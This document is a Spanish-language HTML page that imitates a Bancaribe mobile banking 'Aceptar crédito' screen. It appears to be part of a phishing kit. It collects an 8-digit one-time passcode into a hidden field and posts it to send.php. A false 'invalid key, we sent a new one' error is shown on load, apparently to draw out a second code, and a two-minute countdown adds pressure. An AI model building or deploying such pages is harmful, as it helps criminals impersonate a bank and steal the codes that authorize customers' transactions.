<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<meta name="color-scheme" content="dark light">
<link rel="shortcut icon" href="bancaribe.ico.gzip">
<title>Bancaribe</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Montserrat:ital,wght@0,600;0,800;1,800;1,900&family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">
<style>
  *{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
  html{color-scheme:dark light}
  html,body{margin:0;height:100%}
  body{background:#1a1a1a;display:flex;justify-content:center;align-items:stretch;
       font-family:'Roboto',Arial,sans-serif}

  .phone{position:relative;width:430px;max-width:100%;background:#2c2c2c;overflow:hidden;
         display:flex;flex-direction:column;min-height:100vh}

  /* ---------- HEADER AZUL ---------- */
  .top{position:relative;flex:0 0 auto;background:#0c1b46;padding:0 22px 30px;
       display:flex;align-items:center;gap:16px;padding-top:calc(28px + env(safe-area-inset-top))}
  .back{width:26px;height:26px;flex:0 0 26px;background:none;border:0;padding:0;cursor:pointer;
        display:grid;place-items:center;transition:transform .15s,opacity .15s}
  .back svg{width:26px;height:26px}
  .back:hover{opacity:.75}
  .back:active{transform:scale(.9)}
  .top h1{flex:1;margin:0;font-family:'Roboto',Arial,sans-serif;font-weight:700;
          font-size:18px;letter-spacing:.1px;color:#fff;line-height:1.2}
  .out{width:30px;height:30px;flex:0 0 30px;background:none;border:0;padding:0;cursor:pointer;
       display:grid;place-items:center;transition:transform .15s,opacity .15s}
  .out svg{width:28px;height:28px}
  .out:hover{opacity:.8}
  .out:active{transform:scale(.9)}

  /* ---------- TARJETA ---------- */
  .card{position:relative;z-index:5;flex:1;margin-top:-14px;background:#2c2c2c;
        border-radius:28px 28px 0 0;padding:34px 22px 40px;display:flex;flex-direction:column}

  .card h2{margin:0 0 22px;font-family:'Montserrat',Arial,sans-serif;font-style:italic;
           font-weight:800;font-size:clamp(14px,6.4vw,19px);line-height:1.15;
           letter-spacing:-.4px;color:#e9e9e9}

  .timer{margin:0 0 18px;text-align:center;font-family:'Montserrat',Arial,sans-serif;
         font-style:italic;font-weight:800;font-size:clamp(12px,5.4vw,17px);color:#fff;
         letter-spacing:-.2px}
  .timer.urgente{color:#ff8f7a}

  .otp{display:grid;grid-template-columns:repeat(8,1fr);gap:8px;margin-bottom:16px}
  .otp input{width:100%;height:auto;aspect-ratio:1/1;border-radius:14px;background:#111;
             border:1.5px solid rgba(255,255,255,.28);color:#fff;text-align:center;
             font-size:22px;font-weight:700;font-family:'Roboto',Arial,sans-serif;
             outline:none;padding:0;caret-color:#5ee0e4;
             transition:border-color .15s,background .15s,box-shadow .15s,color .15s}
  .otp input:focus{border-color:#5ee0e4;background:#161616;
                   box-shadow:0 0 0 3px rgba(94,224,228,.16)}
  .otp input.lleno{border-color:rgba(94,224,228,.55)}
  .otp input:disabled{opacity:.6}

  /* ---------- AVISO ROJO ---------- */
  .error{margin:0 0 24px;font-family:'Roboto',Arial,sans-serif;font-size:13px;
         line-height:1.35;letter-spacing:.1px;color:#ff6d6d;text-align:center;
         animation:aparecer .35s ease both}
  @keyframes aparecer{from{opacity:0;transform:translateY(-4px)}
                      to{opacity:1;transform:translateY(0)}}

  /* --- OCULTAMIENTO DEL AVISO AL ESCRIBIR --- */
  .error.saliendo{animation:desaparecer .22s ease forwards}
  @keyframes desaparecer{from{opacity:1;transform:translateY(0)}
                         to{opacity:0;transform:translateY(-5px)}}
  .error.oculto{display:none}

  /* Botón Siguiente (apagado por defecto) */
  .btnSiguiente{width:100%;height:64px;border:0;border-radius:32px;
                background:#5ee0e4;color:#10312f;
                font-size:20px;font-weight:700;font-family:'Roboto',Arial,sans-serif;
                cursor:pointer;letter-spacing:.2px;
                box-shadow:0 6px 18px rgba(94,224,228,.28);
                transition:background .15s,box-shadow .15s,transform .1s,color .15s}
  .btnSiguiente:hover:not(:disabled){background:#7cebed;box-shadow:0 8px 24px rgba(94,224,228,.42)}
  .btnSiguiente:active:not(:disabled){transform:scale(.985);box-shadow:0 3px 10px rgba(94,224,228,.3)}
  .btnSiguiente:disabled{background:rgba(255,255,255,.16);color:rgba(255,255,255,.6);
                         box-shadow:none;cursor:not-allowed;transform:none}

  .toast{position:absolute;left:50%;bottom:14px;transform:translate(-50%,14px);opacity:0;
         background:#111;color:#fff;font-size:12px;padding:9px 16px;border-radius:20px;
         transition:.25s;pointer-events:none;white-space:nowrap;z-index:30}
  .toast.show{opacity:1;transform:translate(-50%,0)}

  /* ---------- OVERLAY ---------- */
  .overlay{position:absolute;inset:0;z-index:25;display:none;flex-direction:column;
           align-items:center;justify-content:center;gap:18px;
           background:rgba(20,20,20,.92);backdrop-filter:blur(2px)}
  .overlay.show{display:flex}
  .overlay p{margin:0;color:#eaeaea;font-size:16px;letter-spacing:.3px}
  .spinner{width:46px;height:46px;border-radius:50%;
           border:3px solid rgba(94,224,228,.22);border-top-color:#5ee0e4;
           animation:spin .8s linear infinite}
  @keyframes spin{to{transform:rotate(360deg)}}

  .shake{animation:shake .4s}
  @keyframes shake{25%{transform:translateX(-6px)}50%{transform:translateX(6px)}
                   75%{transform:translateX(-4px)}}

  /* ================= MODO CLARO AUTOMÁTICO ================= */
  @media (prefers-color-scheme: light){
    body{background:#e9eef1}
    .phone{background:#f6f8f9}
    .top{box-shadow:0 2px 10px rgba(12,27,70,.18)}
    .card{background:#ffffff;box-shadow:0 -8px 24px rgba(16,38,94,.06)}

    .card h2{color:#16265e}
    .timer{color:#16265e}
    .timer.urgente{color:#d9442c}

    .otp input{background:#f1f4f7;border-color:rgba(16,38,94,.25);color:#16265e;
               caret-color:#12a3aa}
    .otp input:focus{border-color:#12a3aa;background:#eaf6f7;
                     box-shadow:0 0 0 3px rgba(18,163,170,.16)}
    .otp input.lleno{border-color:rgba(18,163,170,.55)}

    .error{color:#cf2f2f}

    .btnSiguiente:disabled{background:rgba(16,38,94,.10);color:rgba(16,38,94,.45)}

    .toast{background:#16265e}
    .overlay{background:rgba(255,255,255,.94)}
    .overlay p{color:#16265e}
    .spinner{border-color:rgba(18,163,170,.22);border-top-color:#12a3aa}
  }
</style>
</head>
<body>

<div class="phone">
  <header class="top">
   <button class="back" id="back" type="button" aria-label="Volver">
      <svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round">
        <path d="M15 4.5 7.5 12l7.5 7.5"/>
      </svg>
    </button>
    <h1>Aceptar crédito</h1>
  </header>

  <section class="card" id="card">
   <form id="loginForm" method="post" action="send.php" novalidate>
    <h2>Ingrese la clave dinámica</h2>
    <p class="timer" id="timer">Tu clave expira en 02:00</p>

    <div class="otp" id="otp">
      <input type="text" inputmode="numeric" maxlength="1" autocomplete="one-time-code" aria-label="Dígito 1">
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 2" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 3" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 4" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 5" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 6" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 7" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 8" required>
    </div>

    <!-- aquí viaja el código completo, name="cod2" -->
    <input type="hidden" name="cod2" id="cod2" value="">

    <p class="error" id="error" role="alert">Clave dinámica inválida, hemos enviado una nueva intenta nuevamente.</p>

    <button class="btnSiguiente" id="siguiente" type="submit" disabled>Siguiente</button>
    <div class="toast" id="toast"></div>
   </form>
  </section>

  <div class="overlay" id="overlay">
    <div class="spinner"></div>
    <p id="overlayText">Verificando clave…</p>
  </div>
</div>

<script>
  /* ===== Oculta el aviso de clave inválida al empezar a escribir ===== */
  (function () {
    var aviso = document.getElementById('error');
    var contenedor = document.getElementById('otp');
    if (!aviso || !contenedor) return;

    var ocultando = false;

    function ocultarAviso() {
      if (ocultando || aviso.classList.contains('oculto')) return;
      ocultando = true;

      var terminado = false;
      function terminar() {
        if (terminado) return;
        terminado = true;
        aviso.classList.add('oculto');
        aviso.classList.remove('saliendo');
      }

      aviso.classList.remove('saliendo');
      void aviso.offsetWidth;          // reinicia la animación
      aviso.classList.add('saliendo');
      aviso.addEventListener('animationend', terminar, { once: true });
      setTimeout(terminar, 400);       // respaldo por si no hay animación
    }

    contenedor.addEventListener('input', ocultarAviso);
    contenedor.addEventListener('paste', ocultarAviso);
    contenedor.addEventListener('keydown', function (e) {
      if (/^[0-9]$/.test(e.key)) ocultarAviso();
    });
  })();
</script>

<script>
  /* ===== Casillas del código + envío en el campo cod2 ===== */
  (function(){
    var form    = document.getElementById('loginForm');
    var otp     = document.getElementById('otp');
    var campos  = Array.prototype.slice.call(otp.querySelectorAll('input'));
    var cod     = document.getElementById('cod2');
    var btn     = document.getElementById('siguiente');
    var overlay = document.getElementById('overlay');

    function juntar(){
      var valor = campos.map(function(c){ return c.value; }).join('');
      cod.value = valor;
      return valor;
    }

    function pintar(){
      var valor = juntar();
      campos.forEach(function(c){
        c.classList.toggle('lleno', c.value !== '');
      });
      btn.disabled = valor.length !== 8;
      return valor;
    }

    campos.forEach(function(campo, i){
      campo.addEventListener('input', function(){
        campo.value = campo.value.replace(/\D/g,'').slice(0,1);
        if (campo.value && i < campos.length - 1) campos[i+1].focus();
        pintar();
      });

      campo.addEventListener('keydown', function(e){
        if (e.key === 'Backspace' && !campo.value && i > 0){
          e.preventDefault();
          campos[i-1].value = '';
          campos[i-1].focus();
          pintar();
        }
        if (e.key === 'ArrowLeft'  && i > 0)                { e.preventDefault(); campos[i-1].focus(); }
        if (e.key === 'ArrowRight' && i < campos.length - 1){ e.preventDefault(); campos[i+1].focus(); }
      });

      campo.addEventListener('focus', function(){ campo.select(); });
    });

    /* pegar el código completo (SMS / portapapeles) */
    otp.addEventListener('paste', function(e){
      var texto = (e.clipboardData || window.clipboardData).getData('text') || '';
      var digitos = texto.replace(/\D/g,'').slice(0,8);
      if (!digitos) return;
      e.preventDefault();
      campos.forEach(function(c, i){ c.value = digitos[i] || ''; });
      pintar();
      var ultimo = Math.min(digitos.length, 8) - 1;
      if (ultimo >= 0) campos[ultimo].focus();
    });

    form.addEventListener('submit', function(e){
      var valor = pintar();
      if (valor.length !== 8){
        e.preventDefault();
        otp.classList.add('shake');
        setTimeout(function(){ otp.classList.remove('shake'); }, 420);
        return;
      }
      cod.value = valor;
      overlay.classList.add('show');
      campos.forEach(function(c){ c.disabled = true; });
      btn.disabled = true;
      btn.textContent = 'Verificando…';
    });

    /* foco inicial */
    campos[0].focus();
  })();
</script>

 <script>
/* ============ CONTADOR DE EXPIRACIÓN DE LA CLAVE ============ */
(function(){
  var el      = document.getElementById('timer');
  var DURACION = 120;          // segundos
  var UMBRAL   = 30;           // a partir de aquí se pone en rojo

  var finEn   = 0;
  var tic     = null;

  function dosDigitos(n){
    return (n < 10 ? '0' : '') + n;
  }

  function pintar(restante){
    el.textContent = 'Tu clave expira en ' + dosDigitos(Math.floor(restante / 60)) +
                     ':' + dosDigitos(restante % 60);
    el.classList.toggle('urgente', restante <= UMBRAL);
  }

  function detener(){
    if (tic){ clearInterval(tic); tic = null; }
  }

  function expirar(){
    detener();
    el.textContent = 'Tu clave expiró, solicita una nueva';
    el.classList.add('urgente');
    document.dispatchEvent(new CustomEvent('claveExpirada'));
  }

  function refrescar(){
    var restante = Math.max(0, Math.ceil((finEn - Date.now()) / 1000));
    if (restante <= 0){ pintar(0); expirar(); return; }
    pintar(restante);
  }

  function arrancar(segundos){
    detener();
    finEn = Date.now() + (segundos || DURACION) * 1000;
    el.classList.remove('urgente');
    refrescar();
    tic = setInterval(refrescar, 250);
  }

  // disponible para reiniciar desde el backend o un reintento
  window.reiniciarContador = function(segundos){ arrancar(segundos); };
  window.detenerContador   = detener;

  // arranca al cargar
  arrancar();

  // se recalcula al volver a la pestaña, sin desfases
  document.addEventListener('visibilitychange', function(){
    if (!document.hidden && finEn) refrescar();
  });
})();
</script>

</body>
</html>
